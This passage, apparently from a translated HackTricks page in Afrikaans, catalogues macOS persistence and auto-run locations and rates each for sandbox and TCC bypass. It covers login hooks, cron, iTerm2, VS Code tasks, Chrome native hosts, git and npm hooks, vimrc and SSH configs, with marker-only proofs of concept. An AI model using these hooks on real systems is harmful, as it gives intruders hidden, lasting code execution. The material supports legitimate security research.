- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [🟠](https://emojipedia.org/large-orange-circle)
  - Jy kan dalk ekstra TCC-toegang kry

#### <span class="translation-source-anchor" id="location-5"></span>Ligging

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Beskrywing en uitbuiting

QuickLook-inproppe kan uitgevoer word wanneer jy **die voorskou van ’n lêer aktiveer** (druk die spasiebalk terwyl die lêer in Finder gekies is) en ’n **inprop wat daardie lêertipe ondersteun** , geïnstalleer is.<sup>[[8]](#references)</sup>

Jy kan jou eie QuickLook-inprop saamstel, dit op een van die vorige liggings plaas om dit te laai, en dan na ’n ondersteunde lêer gaan en die spasiebalk druk om dit te aktiveer.

Hierdie paaie verwys na verouderde `.qlgenerator`-bundels; [Apple se argitektuurgids vir Quick Look](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) dokumenteer die soekvolgorde en ooreenstemmende lêertipes. Huidige Quick Look-**appuitbreidings** word saam met ’n app verpak en het ander registrasie- en uitvoeringsreëls. Die teenwoordigheid van ’n generator bevestig nie dat dit vir tipeseleksie wen of dat sy kode in Finder self loop nie. Die verouderde generator-roete is aan die hand van dokumentasie en die teenwoordigheid van gidse nagegaan; geen generator is op die navorsings-Mac geïnstalleer of gelaai nie.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Aanmeld-/afmeldhakies~~

> [!CAUTION]
> Dit het nie vir my gewerk nie, nóg met die gebruiker se LoginHook nóg met die wortelgebruiker se LogoutHook

**Skrywe**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Nuttig om sandbox-beperkings te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Ligging

- Jy moet iets soos `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh` kan uitvoer
  - `Lo`vind in `~/Library/Preferences/com.apple.loginwindow.plist`

Hulle is verouderd, maar kan gebruik word om opdragte uit te voer wanneer ’n gebruiker aanmeld.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Hierdie instelling word gestoor in `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Om dit te verwyder:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Die wortelgebruiker s’n word gestoor in **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`**

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Voorwaardelike omseiling van sandbox-beperkings

> [!TIP]
> Hier kan jy beginliggings vind wat nuttig is vir **omseiling van sandbox-beperkings** , waardeur jy eenvoudig iets kan uitvoer deur dit **na ’n lêer te skryf** en **minder algemene toestande te verwag** , soos spesifieke **geïnstalleerde programme, handelinge deur ’n “ongewone” gebruiker** of omgewings.

### Cron

**Skrywe**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Nuttig om sandbox-beperkings te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Jy moet egter die `crontab`-binêre lêer kan uitvoer
  - Of wortelgebruiker wees
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Ligging

- **`/usr/lib/cron/tabs/`**
  - Worteltoegang word vereis vir direkte skryftoegang. Geen worteltoegang word vereis as jy `crontab <file>` kan uitvoer nie
  - **Sneller**: Die skedule in die geïnstalleerde crontab. `at` en `periodic` is afsonderlike meganismes hieronder.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Beskrywing en uitbuiting

Lys die cron-take van die **huidige gebruiker** met:

```bash
crontab -l
```

Die stelsel se cron-daemon se launchd-plist het ’n `QueueDirectories`-inskrywing vir `/usr/lib/cron/tabs`; dit is waar geïnstalleerde gebruiker-crontabs gehou word. Om ander gebruikers se crontabs te inspekteer, vereis worteltoegang:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

In ’n weggooibare rekening kan ’n gebruiker-croninskrywing wat slegs ’n merker bevat, met `crontab` geïnstalleer en verwyder word nadat dit waargeneem is. Deur `crontab <file>` uit te voer, **vervang die rekening se hele bestaande crontab**, dus stoor en herstel dit as die rekening nie weggooibaar is nie:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Uiteensetting: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 het vroeër TCC-toestemmings verleen

#### <span class="translation-source-anchor" id="locations-2"></span>Liggings

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Sneller**: Begin iTerm2 met ’n geskikte Python API-skrip in daardie vouer
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Sneller**: Begin iTerm2; die AppleScript-opstartskakel word afsonderlik gedokumenteer
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Sneller**: Skep ’n sessie met die profiel waarvan die opdrag of aanvanklike teks die loonvrag aanroep

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Beskrywing en uitbuiting

Die [huidige iTerm2 Python API-gids](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) dokumenteer outomatiese **Python** -skripte in `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Dit bevestig nie dat ’n willekeurige uitvoerbare `.sh`-lêer in daardie vouer uitgevoer word nie. Stoor dit vir ’n weggooibare rekening as `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

Die [huidige iTerm2 AppleScript-gids](https://iterm2.com/documentation-scripting.html) dokumenteer afsonderlik `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`, met ’n ouer `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt`-terugvalopsie wanneer die moderne vouer nie bestaan nie. ’n AppleScript wat slegs ’n merker bevat, is:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Hierdie skripvoorbeelde is teen iTerm2 se dokumentasie nagegaan, maar nie in die aktiewe werkskermsessie uitgevoer nie. Nadat jy dit in ’n weggooibare rekening getoets het, verwyder die toetsskrip en onderskeidelik `/tmp/ht-iterm-autolaunch-marker` of `/tmp/iterm2-autolaunchscpt`.

Die iTerm2-voorkeure in **`~/Library/Preferences/com.googlecode.iterm2.plist`** kan ’n profielopdrag of aanvanklike teks spesifiseer. Laasgenoemde word in ’n sessie ingetik; uitvoering hang daarvan af of ’n dop dit interpreteer. [iTerm2 se profieldokumentasie](https://iterm2.com/documentation-preferences-profiles-general.html) beskryf die opdrag wat uitgevoer word wanneer ’n nuwe sessie met daardie profiel geskep word.

Hierdie instelling kan in die iTerm2-instellings opgestel word:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

En die opdrag word in die voorkeure weerspieël:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Inspekteer vir ’n veilige beoordeling die gekose profiel in iTerm2 se instellings of lees ’n kopie van die voorkeurlêer. As `Initial Text` in ’n aktiewe profiel verander word, sal dit ’n gebruiker se sessies beïnvloed; daarom is geen voorkeur op die navorsings-Mac verander nie.

### xbar

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar xbar moet geïnstalleer wees
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Dit versoek Toeganklikheidstoestemmings

#### <span class="translation-source-anchor" id="location-8"></span>Ligging

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Sneller**: Sodra xbar uitgevoer word

#### <span class="translation-source-anchor" id="description-1"></span>Beskrywing

As die gewilde program [**xbar**](https://github.com/matryer/xbar) geïnstalleer is, is dit moontlik om ’n dopskrip in **`~/Library/Application\ Support/xbar/plugins/`** te skryf wat uitgevoer sal word wanneer xbar begin word:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Beskrywing**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar Hammerspoon moet geïnstalleer wees
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Dit versoek Toeganklikheidstoestemmings

#### <span class="translation-source-anchor" id="location-9"></span>Ligging

- **`~/.hammerspoon/init.lua`**
  - **Sneller**: Sodra Hammerspoon uitgevoer word

#### <span class="translation-source-anchor" id="description-2"></span>Beskrywing

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) dien as ’n outomatiseringsplatform vir **macOS** en gebruik die **LUA-skriptaal** vir sy bedrywighede. Dit ondersteun veral die integrasie van volledige AppleScript-kode en die uitvoering van dopskripte, wat sy skripmoontlikhede aansienlik uitbrei.<sup>[[13]](#references)</sup>

Die toepassing soek na een lêer, `~/.hammerspoon/init.lua`, en wanneer dit begin word, sal die skrip uitgevoer word.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Nuttig om sandboxing te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar BetterTouchTool moet geïnstalleer wees
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Dit versoek die toestemmings vir Outomatisering-kortpaaie en Toeganklikheid

#### <span class="translation-source-anchor" id="location-10"></span>Ligging

- ’n Skriplêer waarna **reeds verwys word** deur ’n geaktiveerde BetterTouchTool-voorinstelling, of die konfigurasie van daardie voorinstelling onder `~/Library/Application Support/BetterTouchTool/`. Die presiese skrippad hang af van hoe die voorinstelling opgestel is.

[BetterTouchTool se aksieverwysing](https://docs.folivora.ai/docs/actions/action-definitions/) dokumenteer dopskrif- en agtergrondopdragaksies. Die opgestelde sleutelbord-, muis-, raak-, legstuk- of ander gebeurtenis moet plaasvind terwyl die betrokke voorinstelling aktief is; [die snellerhandleiding](https://docs.folivora.ai/docs/configuration/new-trigger/) wys hierdie kombinasie. ’n Willekeurige lêer in die toepassingsteun-gids is nie ’n sneller nie. ’n Reeds opgestelde aksie wat ’n eksterne, skryfbare skrip laai, is ’n meer beperkte skryf-na-uitvoering-teiken. Kode loop onder die BetterTouchTool-gebruiker se rekening, onderhewig aan die werklike macOS-toestemmings. BetterTouchTool was nie in `/Applications` op die navorsings-Mac geïnstalleer nie, dus is geen voorinstelling plaaslik verander of uitgevoer nie.

### Alfred

- Nuttig om sandboxing te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar Alfred moet geïnstalleer wees
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - Dit versoek toestemmings vir Outomatisering, Toeganklikheid en selfs Volskyftoegang

#### <span class="translation-source-anchor" id="location-11"></span>Ligging

- ’n Skrip of lêer waarna **reeds verwys word** deur ’n geïnstalleerde Alfred-werkvloei, of daardie werkvloei binne die gebruiker se opgestelde `Alfred.alfredpreferences`-gids. Die voorkeurgids kan gesinchroniseer word en het nie ’n vaste, universele pad nie.

[Alfred se werkvloei-handleiding](https://www.alfredapp.com/help/workflows/) beskryf die Powerpack-voorvereiste en installasie deur die gebruikerskoppelvlak. ’n Geïnstalleerde werkvloei se snelsleutel, sleutelwoord of ander opgestelde sneller moet afgaan; [Alfred se snelsleutelvoorbeeld](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) demonstreer ’n skripaksie. [Alfred se omgewingsverwysing](https://www.alfredapp.com/help/workflows/script-environment-variables/) stel die gekose voorkeurpad beskikbaar as `alfred_preferences`. Om ’n ongeregistreerde werkvloeilêer in ’n willekeurige gids te plaas, bewys nie dat dit geïnstalleer of uitgevoer sal word nie. Kode loop as die aangemelde Alfred-gebruiker met sy werklike macOS-regte. Alfred was nie in `/Applications` op die navorsings-Mac nie, dus is hierdie roete slegs op grond van dokumentasie beoordeel.

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Raycast Script Commands en uitbreiding-verversing

- **Skryfdoelwit:** ’n Uitvoerbare skrip in ’n gids wat **reeds bygevoeg** is onder Raycast-instellings → Script Commands. Raycast skandeer nie ’n willekeurige nuutgeskepte gids nie. [Raycast se Script Commands-gids](https://manual.raycast.com/script-commands) dokumenteer gidsregistrasie.
- **Sneller en identiteit:** ’n Gebruiker roep die geïndekseerde opdrag aan, ’n gekonfigureerde snelsleutel of terugvalopsie roep dit aan, of Raycast verfris ’n `inline`-skrip volgens sy gekonfigureerde `@raycast.refreshTime`. Die skrip loop deur sy tolk as die aangemelde Raycast-gebruiker. Die [opwaartse metadata-verwysing](https://github.com/raycast/script-commands#metadata) beperk outomatiese verversing tot inline-opdragte, en [Raycast se uitbreidingsmanifes](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) ondersteun afsonderlik ’n `interval` vir geïnstalleerde `no-view`- of `menu-bar`-uitbreidingsopdragte. Om bloot ’n gewone skripopdrag by te voeg, skeduleer dit nie.

Vir ’n weggooibare rekening met ’n geregistreerde skripgids, is ’n inline-skrip wat slegs ’n merker skryf:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Stoor dit in die geregistreerde gids, maak dit uitvoerbaar en laat Raycast dit verfris. Verwyder dan daardie lêer en `/tmp/ht-raycast-refresh-marker`. Raycast is nie onder sy gewone naam `/Applications` op die navorsings-Mac gevind nie, dus word hierdie inligting deur dokumentasie gestaaf en is dit nie plaaslik uitgevoer nie. Toeganklikheid, outomatisering en lêertoestemmings bly onderhewig aan macOS-toestemmingsversoeke.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Outomatiese werkruimtetake in Visual Studio Code

- **Skryfdoelwit:** `.vscode/tasks.json` binne ’n werkruimte wat die gebruiker sal oopmaak.
- **Sneller:** Wanneer daardie werkruimte in VS Code oopgemaak word, maar slegs wanneer die vouer vertrou word **en** outomatiese take toegelaat is. ’n Werkruimte wat nie vertrou word nie, voer nooit outomatiese take uit nie; die verstekinstelling vra die gebruiker om toestemming voor die eerste outomatiese uitvoering. [VS Code-taakdokumentasie](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) en [dokumentasie oor werkruimtetrust](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) beskryf albei vereistes.
- **Uitvoeringsidentiteit:** Die VS Code-gebruiker se rekening, deur die gekonfigureerde taakproses. Dit is toepassingspesifieke uitvoering, nie aanhoudendheid by aanmelding nie.

Plaas hierdie taak wat slegs ’n merker skryf in `.vscode/tasks.json` in ’n **nuwe, weggooibare werkruimte**:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Nadat jy die vertroude werkruimte oopgemaak en outomatiese take toegelaat het, kyk vir `.autostart-task-ran`. Verwyder die taakinskrywing en merker om op te ruim. **Dit is teen Microsoft se dokumentasie en die geïnstalleerde VS Code 1.139.1-bundel nagegaan; dit is nie in die aktiewe lessenaarsessie uitgevoer nie.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Chrome-inheemse boodskapgashere

- **Skryfdoelwit:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` vir die huidige gebruiker, of `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` vir alle gebruikers (administrateur-skryftoegang vereis). Chromium en Chrome for Testing gebruik verskillende gidse; sien [Chrome se huidige padtabel](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Sneller:** ’n Geïnstalleerde Chrome-uitbreiding met die `nativeMessaging`-toestemming roep `chrome.runtime.connectNative()` of `chrome.runtime.sendNativeMessage()` met die manifes se presiese gasheernaam aan. Chrome begin dan die gasheertoepassing. Om Chrome bloot oop te maak, voer nie ’n arbitrêre nuwe inheemse gasheer uit nie; om ’n manifes te skep sonder ’n aanroepende uitbreiding doen niks. [Chrome se gids vir inheemse boodskappe](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) dokumenteer hierdie handdruk.
- **Uitvoeringsidentiteit:** Die Chrome-gebruiker se rekening. Die manifes moet ’n absolute pad na die uitvoerbare lêer aandui en die oorsprong van die aanroepende uitbreiding uitdruklik toelaat.

In ’n weggooibare blaaierrekening met ’n toetsuitbreiding demonstreer die volgende paar lêers die skakel tussen skryf en uitvoering. Die manifes se lêernaam moet ooreenstem met sy `name`, en `TEST_EXTENSION_ID` moet deur daardie uitbreiding se werklike ID vervang word:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Stoor hierdie JSON as `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. Die merker-alleen-uitvoerbare lêer by die manifes se `path` kan die volgende bevat:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Nadat die toetsuitbreiding `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` vanaf sy dienswerker of uitbreidingsbladsy aanroep, bewys die merker dat die gasheer begin het. Hierdie minimale gasheer implementeer nie Chrome se antwoordprotokol met lengtevoorvoegsel nie, daarom kan die uitbreiding ’n boodskapfout rapporteer nadat die merker geskryf is. Verwyder die toetsmanifes, gasheer en merker om op te ruim. Op macOS 26.5.2 was die Chrome-toepassing en albei manifesgidse teenwoordig; **die aktiewe Chrome-profiel is nie gewysig of gebruik nie**.

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Karabiner-Elements-opdragte vir sleutelgebeurtenisse

- **Skryfdoel:** `~/.config/karabiner/karabiner.json` in ’n rekening waar Karabiner-Elements geïnstalleer is en loop. [Karabiner se gids oor lêerliggings](https://karabiner-elements.pqrs.org/docs/json/location/) sê dat die toepassing hierdie lêer dophou en herlaai nadat daarheen geskryf is. JSON-lêers in `assets/complex_modifications` is slegs invoerbare voorafinstellings; om bloot een daar te skryf, aktiveer nie ’n reël nie.
- **Sneller:** Die ingestelde sleutelgebeurtenis nadat die reël aktief is. Die [`to.shell_command`-verwysing](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) dokumenteer die uitvoering van opdragte. Dit is nie kode-uitvoering wanneer jy aanmeld of elke keer wanneer ’n lêer geskryf word nie.
- **Uitvoeringsidentiteit:** Die aangemelde gebruiker wat Karabiner se gebruikersproses laat loop. Toestemmings wat die toepassing self toegestaan is en enige TCC-toegang hang van die toepassing en weergawe af.

Voeg vir ’n weggooibare toetsrekening hierdie reëlvoorwerp by die `complex_modifications.rules`-skikking van die gekose profiel in `karabiner.json`, en behou die res van daardie profiel. Druk F18 om ’n onskadelike merker te skep en verwyder dan hierdie reël en die merker. F18 is gekies om te keer dat ’n gewone tiktoets vervang word:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements was nie op die macOS 26.5.2-toetsmasjien in `/Applications` geïnstalleer nie; dit is dus ’n PoC wat deur dokumentasie gestaaf word, eerder as ’n plaaslike looptydresultaat.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Git-hake in ’n plaaslike bewaarplek

- **Skryfdoel:** ’n Uitvoerbare haak, soos `<repo>/.git/hooks/post-checkout`. As `core.hooksPath` reeds ingestel is, gebruik eerder daardie gekonfigureerde gids. ’n Haak wat as ’n gewone nagespoorde bronlêer vasgelê is, word nie outomaties in ’n kloon geïnstalleer nie.
- **Sneller:** Die ooreenstemmende Git-bewerking. Byvoorbeeld, `post-checkout` loop ná `git checkout` of `git switch`, en kan ook ná ’n kloon of werksboomskepaksie loop. [Git se haakverwysing](https://git-scm.com/docs/githooks) lys die gebeurtenisse en die vereiste uitvoerbare-lêerbis; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) verander die gids waarin gesoek word.
- **Uitvoeringsidentiteit:** Die rekening wat Git laat loop. Die haak kan slegs loop as die doeltreffende haakgids van die bewaarplek skryfbaar is vir die gebruiker en dié gebruiker later die betrokke Git-bewerking uitvoer.

Hierdie merker-alleen-PoC skep ’n heeltemal weggooibare bewaarplek, installeer een haak en skakel van tak. Dit is suksesvol met Apple Git 2.50.1 op macOS 26.5.2 uitgevoer:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>npm-lewensiklusskripte in ’n projek

- **Teikendoel:** Die `scripts`-kaart in ’n skryfbare projek se `package.json`, of ’n geïnstalleerde afhanklikheidspakket waarvan die gebruiker se lewensiklusskrip uitgevoer sal word. Dit is ’n haakplek in die ontwikkelingswerkvloei, nie uitvoering wanneer ’n gids oopgemaak word nie.
- **Sneller en identiteit:** ’n Latere `npm install` of `npm ci` met lewensiklusskripte toegelaat, voer `preinstall`, `install` en `postinstall` uit as die gebruiker wat npm aanroep. ’n Gewone `npm run <name>` voer ook ooreenstemmende `pre<name>`- en `post<name>`-skripte uit. [npm se lewensiklusverwysing](https://docs.npmjs.com/cli/v11/using-npm/scripts) lys die gebeurtenisse; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) kan installasie-lewensiklusskripte onderdruk. Weergawe- en beleidsinstellings kan verander wat toegelaat word, dus moet die teikenweergawe van npm nagegaan word.

Hierdie PoC met slegs merkers is met plaaslike npm in ’n weggooibare, leë gids uitgevoer. Dit laai nie afhanklikhede af nie en verander nie ’n gebruiker se projek nie:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Dit verskil van Python-tolk se opstartlêers: npm moet die toepaslike installasie- of uitvoerhandeling verrig, terwyl Python `site`-kode tydens ’n gewone tolkaanroep gelaai kan word. Generiese `Makefile`-teikens en definisies van boutake vereis eweneens dat die gebruiker of ’n reeds opgestelde nutsmiddel daardie teiken aanroep; hulle is nie afsonderlike outomatiese OS-opstartepaaie nie.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Vim-opstartkonfigurasie

- **Teikendoel:** `~/.vimrc` vir die gebruiker wat Vim sal begin (of ’n ander opstartlêer wat volgens Vim se inisialiseringsvolgorde gekies word). [Vim se opstartverwysing](https://vimhelp.org/starting.txt.html) dokumenteer die lêer en die `VIMINIT`/`EXINIT`-oorrides.
- **Sneller:** ’n Latere gewone Vim-begin wat hierdie konfigurasie laai. Vim se `-u NONE` omseil die gebruiker se vimrc. Dit is uitvoering eie aan die redigeerder, nie ’n OS-aanmeldsneller nie.
- **Uitvoeringsidentiteit:** Die Vim-gebruiker se rekening.

Die volgende geïsoleerde PoC is teen macOS se `/usr/bin/vim` uitgevoer; dit skryf geen werklike Vim-voorkeure of oop dokumente nie:

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovim het ’n afsonderlike gebruikerskonfigurasiepad, `$XDG_CONFIG_HOME/nvim/init.lua` of `init.vim`, en laai ook skripte in sy `plugin/`-looptydgidse volgens sy [opstartdokumentasie](https://neovim.io/doc/user/starting/). Neovim was nie op die macOS 26.5.2-toetsmasjien geïnstalleer nie, dus is hierdie variant nie daar uitgevoer nie.

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>SSH-kliëntkonfigurasieopdragte

- **Teikendoel:** `~/.ssh/config`, of ’n ander lêer wat dit reeds insluit. Dit is ’n **kliënt** -konfigurasielêer; dit is apart van die bedienerkantse `~/.ssh/rc` wat hieronder beskryf word.
- **Sneller:** ’n Ooreenstemmende `ssh`-aanroep. `Match exec` voer ’n plaaslike opdrag uit terwyl die kliënt sy konfigurasie evalueer, selfs met `ssh -G`, wat konfigurasie druk sonder om te koppel. `ProxyCommand` loop wanneer die kliënt ’n ooreenstemmende verbinding opstel. `LocalCommand` loop slegs ná ’n suksesvolle verbinding en vereis `PermitLocalCommand yes` (die verstekwaarde is `no`). Hierdie opsies het verskillende tydsberekening en voorvereistes; ’n skryfbewerking op sigself voer hulle nie uit nie. Sien die stroomop-[OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5).
- **Uitvoeringsidentiteit:** Die plaaslike gebruiker wat `ssh` uitvoer. ’n Ooreenstemmende gasheer, ’n toepaslike konfigurasielêer en enige vereiste verbinding is nodig. `ssh -F` kan ’n ander konfigurasielêer kies.

Hierdie PoC met slegs merkers is met Apple se SSH-kliënt op macOS 26.5.2 uitgevoer. `-G` toets `Match exec` sonder om ’n netwerkverbinding te maak of die gebruiker se werklike SSH-konfigurasie te lees:

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>Ontfouter-inisialiseringlêers

- **Skryf na:** `~/.lldbinit` of die hoërprioriteit-toepassingspesifieke lêer, soos `~/.lldbinit-lldb`. LLDB lees een tydens die ontfouter se opstart. ’n `.lldbinit` in die huidige gids word by verstek **nie** uitgevoer nie; die gebruiker moet `target.load-cwd-lldbinit` aktiveer of `--local-lldbinit` deurgee. Sien die [LLDB-handleiding](https://lldb.llvm.org/man/lldb.html).
- **Sneller en identiteit:** Die gebruiker begin LLDB sonder `--no-lldbinit`; opdragte word as daardie gebruiker uitgevoer. Om bloot ’n projek oop te maak, beteken nie dat die projek se `.lldbinit` uitgevoer word nie.

Die volgende toets met slegs merkers is uitgevoer met LLDB op macOS 26.5.2, met ’n geïsoleerde tuisgids en werkgids:

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

